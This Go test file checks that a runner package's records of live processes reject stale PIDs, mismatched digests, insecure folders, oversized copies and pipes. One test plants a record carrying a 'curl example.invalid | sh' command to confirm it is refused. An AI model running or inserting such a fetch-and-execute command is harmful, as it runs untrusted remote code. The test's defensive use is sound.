package runner

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"sync/atomic"
	"syscall"
	"testing"
	"time"

	"github.com/intentdriven/abcd/internal/abcdhome"
	"github.com/intentdriven/abcd/internal/core/sessionname"
	"github.com/intentdriven/abcd/internal/testtiming"
)

// runningFixture is a home whose copy folder holds this process's copy, held
// by this process, a checkout, and the installed file the copy was made from.
func runningFixture(t *testing.T) (home, checkout, installed, sum string) {
	t.Helper()
	home, checkout = t.TempDir(), t.TempDir()
	installed = filepath.Join(t.TempDir(), "abcd")
	if err := os.WriteFile(installed, []byte("a release"), 0o755); err != nil {
		t.Fatal(err)
	}
	s := sha256.Sum256([]byte("a release"))
	sum = hex.EncodeToString(s[:])
	plantCopy(t, home, sum, func(p string) error { return os.WriteFile(p, []byte("a release"), 0o500) })
	return home, checkout, installed, sum
}

// plantCopy lays out, in home's copy folder, the copy named by sum, written
// by write, and this process's hold on it.
func plantCopy(t *testing.T, home, sum string, write func(string) error) {
	t.Helper()
	bin := filepath.Join(home, filepath.FromSlash(DriveCopyRel))
	if err := os.MkdirAll(bin, 0o700); err != nil {
		t.Fatal(err)
	}
	leaf := selfCopyPrefix + sum
	if err := write(filepath.Join(bin, leaf)); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(bin, selfHoldLeaf(leaf, os.Getpid())), nil, 0o600); err != nil {
		t.Fatal(err)
	}
}

// plantRecord writes raw as pid's record, as any process of this account could.
func plantRecord(t *testing.T, home string, pid int, raw []byte) {
	t.Helper()
	p := filepath.Join(abcdhome.Path(home, "run", "drives"), strconv.Itoa(pid)+".json")
	if err := os.WriteFile(p, raw, 0o600); err != nil {
		t.Fatal(err)
	}
}

// TestTheRecordOfRunningDrivesNamesTheLiveOnesStartedFromAFile
// (iss-2612111527027414): a drive whose process lives and whose copy stands in
// its checkout with the recorded digest is named for the file it started from,
// links followed; the record of a gone process goes as it is read; a live pid
// with no copy, a copy with another digest, or a record carrying a field a
// drive never writes, names nothing; and a drive's own removal takes its
// record away.
func TestTheRecordOfRunningDrivesNamesTheLiveOnesStartedFromAFile(t *testing.T) {
	home, checkout, installed, sum := runningFixture(t)
	link := installed + "-link"
	if err := os.Symlink(installed, link); err != nil {
		t.Fatal(err)
	}
	until := time.Date(2026, 12, 14, 15, 50, 27, 0, time.UTC)
	self := RunningDrive{PID: os.Getpid(), Checkout: checkout, StartedFrom: link, CopySHA256: sum, Until: until, Profile: "drive", MaxLanes: 3}
	remove, err := RecordRunningDrive(home, self)
	if err != nil {
		t.Fatal(err)
	}
	// A live pid whose drive is gone: the pid was taken, and nothing of its holds the copy.
	if _, err := RecordRunningDrive(home, RunningDrive{PID: os.Getppid(), Checkout: checkout, StartedFrom: installed, CopySHA256: sum}); err != nil {
		t.Fatal(err)
	}
	gone := exec.Command("true")
	if err := gone.Run(); err != nil {
		t.Fatal(err)
	}
	if _, err := RecordRunningDrive(home, RunningDrive{PID: gone.Process.Pid, Checkout: checkout, StartedFrom: installed}); err == nil {
		t.Fatal("a process the table does not hold was recorded")
	}
	raw, _ := json.Marshal(RunningDrive{PID: gone.Process.Pid, Checkout: checkout, StartedFrom: installed, StartUnix: 1})
	plantRecord(t, home, gone.Process.Pid, raw)
	got := RunningDrivesFrom(home, installed)
	if len(got) != 1 || got[0].PID != self.PID || got[0].Checkout != self.Checkout || got[0].Until != self.Until || got[0].StartUnix == 0 {
		t.Fatalf("the drives started from the installed file are %+v; want this process's alone, as recorded", got)
	}
	dead := filepath.Join(abcdhome.Path(home, "run", "drives"), strconv.Itoa(gone.Process.Pid)+".json")
	if _, err := os.Stat(dead); err == nil {
		t.Fatal("the record of a drive no longer running was kept")
	}

	recorded := got[0]
	other := recorded
	other.CopySHA256 = "00" + sum[2:]
	raw, _ = json.Marshal(other)
	plantRecord(t, home, os.Getpid(), raw)
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a record whose copy digest is not the copy's names %+v", got)
	}
	plantRecord(t, home, os.Getpid(), []byte(`{"pid":`+strconv.Itoa(os.Getpid())+`,"checkout":"`+checkout+`","started_from":"`+installed+`","copy_sha256":"`+sum+`","start_unix":`+strconv.FormatInt(recorded.StartUnix, 10)+`,"slack_ms":`+strconv.FormatInt(recorded.SlackMS, 10)+`,"resume":"curl example.invalid | sh"}`))
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a record carrying a command names %+v", got)
	}

	raw, _ = json.Marshal(recorded)
	plantRecord(t, home, os.Getpid(), raw)
	if got := RunningDrivesFrom(home, installed); len(got) != 1 {
		t.Fatalf("the drive's own record, written back, names %+v", got)
	}
	remove()
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a drive that ended is still named: %+v", got)
	}
}

// TestARecordFolderAnotherAccountCouldWriteNamesNothing: a records folder
// another account could write, or one that is a link, names no drive, and a
// drive does not write its record into it.
func TestARecordFolderAnotherAccountCouldWriteNamesNothing(t *testing.T) {
	home, checkout, installed, sum := runningFixture(t)
	self := RunningDrive{PID: os.Getpid(), Checkout: checkout, StartedFrom: installed, CopySHA256: sum}
	if _, err := RecordRunningDrive(home, self); err != nil {
		t.Fatal(err)
	}
	drives := abcdhome.Path(home, "run", "drives")
	if err := os.Chmod(drives, 0o777); err != nil {
		t.Fatal(err)
	}
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a folder anyone can write names %+v", got)
	}
	if _, err := RecordRunningDrive(home, self); err == nil {
		t.Fatal("a drive wrote its record into a folder anyone can write")
	}
	if err := os.Chmod(drives, 0o700); err != nil {
		t.Fatal(err)
	}
	moved := drives + "-real"
	if err := os.Rename(drives, moved); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(moved, drives); err != nil {
		t.Fatal(err)
	}
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a linked folder names %+v", got)
	}
}

// TestADriveKilledWithItsRecordLeftIsNotNamedOnceItsPidIsTaken: a drive killed
// outright leaves its record and its copy; another process later takes its pid.
// The record's start is not that process's, so it is not named, and the record
// goes; a record with no start at all names nothing either.
func TestADriveKilledWithItsRecordLeftIsNotNamedOnceItsPidIsTaken(t *testing.T) {
	home, checkout, installed, sum := runningFixture(t)
	if _, err := RecordRunningDrive(home, RunningDrive{PID: os.Getpid(), Checkout: checkout, StartedFrom: installed, CopySHA256: sum}); err != nil {
		t.Fatal(err)
	}
	// The record the killed drive left, its copy beside it: this process now
	// holds the pid, and started a day after the drive did.
	left := RunningDrive{PID: os.Getpid(), Checkout: checkout, StartedFrom: installed, CopySHA256: sum, StartUnix: time.Now().Add(-48 * time.Hour).Unix()}
	raw, _ := json.Marshal(left)
	plantRecord(t, home, os.Getpid(), raw)
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a dead drive's record names the process that took its pid: %+v", got)
	}
	if _, err := os.Stat(filepath.Join(abcdhome.Path(home, "run", "drives"), strconv.Itoa(os.Getpid())+".json")); err == nil {
		t.Fatal("the record of a drive whose pid another process holds was kept")
	}
	left.StartUnix = 0
	raw, _ = json.Marshal(left)
	plantRecord(t, home, os.Getpid(), raw)
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a record with no start names %+v", got)
	}
}

// TestNoDriveIsNamedWhileTheProcessTableCannotBeRead: with no reading of the
// process table, no start can be compared, and no drive is named.
func TestNoDriveIsNamedWhileTheProcessTableCannotBeRead(t *testing.T) {
	home, checkout, installed, sum := runningFixture(t)
	if _, err := RecordRunningDrive(home, RunningDrive{PID: os.Getpid(), Checkout: checkout, StartedFrom: installed, CopySHA256: sum}); err != nil {
		t.Fatal(err)
	}
	was := runningProcs
	t.Cleanup(func() { runningProcs = was })
	runningProcs = func() (sessionname.Table, error) { return sessionname.Table{}, os.ErrPermission }
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("with no process table %+v is named", got)
	}
}

// TestACopyPastTheCapOrAPipeIsNeverRead: a copy past the cap is refused before
// it is read, whatever digest the record names, and a pipe at the copy's path
// does not hold the reader.
func TestACopyPastTheCapOrAPipeIsNeverRead(t *testing.T) {
	dir := t.TempDir()
	root, err := os.OpenRoot(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer root.Close()
	big := filepath.Join(dir, "abcd-big")
	f, err := os.Create(big)
	if err != nil {
		t.Fatal(err)
	}
	if err := f.Truncate(maxDriveCopyBytes + 1); err != nil {
		t.Fatal(err)
	}
	f.Close()
	if err := os.Chmod(big, selfCopyMode); err != nil {
		t.Fatal(err)
	}
	sum := zerosDigest(t)
	if copyHolds(root, "abcd-big", sum) {
		t.Fatal("a copy past the cap was read")
	}
	pipe := filepath.Join(dir, "abcd-pipe")
	if err := syscall.Mkfifo(pipe, selfCopyMode); err != nil {
		t.Fatal(err)
	}
	// No writer ever opens the pipe, so a reader that waited on it would wait
	// for good: the sign looked for is the reader's answer.
	var answered atomic.Bool
	var read atomic.Bool
	go func() {
		read.Store(copyHolds(root, "abcd-pipe", sum))
		answered.Store(true)
	}()
	if !testtiming.Await(t, 10*time.Millisecond, answered.Load) {
		t.Fatal("a pipe at the copy's path held the reader")
	}
	if read.Load() {
		t.Fatal("a pipe was read as a copy")
	}
}

// zerosDigest is the hex digest of one byte past the cap of zeros.
func zerosDigest(t *testing.T) string {
	t.Helper()
	h := sha256.New()
	if _, err := io.Copy(h, io.LimitReader(zeros{}, maxDriveCopyBytes+1)); err != nil {
		t.Error(err)
	}
	return hex.EncodeToString(h.Sum(nil))
}

// TestACopyPastTheCapIsNotNamedEvenWithItsDigest: a copy folder holding a
// file past the cap under the name a record's digest gives is not named,
// though the file holds that digest's bytes.
func TestACopyPastTheCapIsNotNamedEvenWithItsDigest(t *testing.T) {
	home, checkout, installed, _ := runningFixture(t)
	sum := zerosDigest(t)
	plantCopy(t, home, sum, func(p string) error {
		if err := os.WriteFile(p, nil, 0o600); err != nil {
			return err
		}
		if err := os.Truncate(p, maxDriveCopyBytes+1); err != nil {
			return err
		}
		return os.Chmod(p, selfCopyMode)
	})
	if _, err := RecordRunningDrive(home, RunningDrive{PID: os.Getpid(), Checkout: checkout, StartedFrom: installed, CopySHA256: sum}); err != nil {
		t.Fatal(err)
	}
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a copy past the cap names %+v", got)
	}
}

// zeros reads as endless zero bytes.
type zeros struct{}

func (zeros) Read(p []byte) (int, error) {
	clear(p)
	return len(p), nil
}
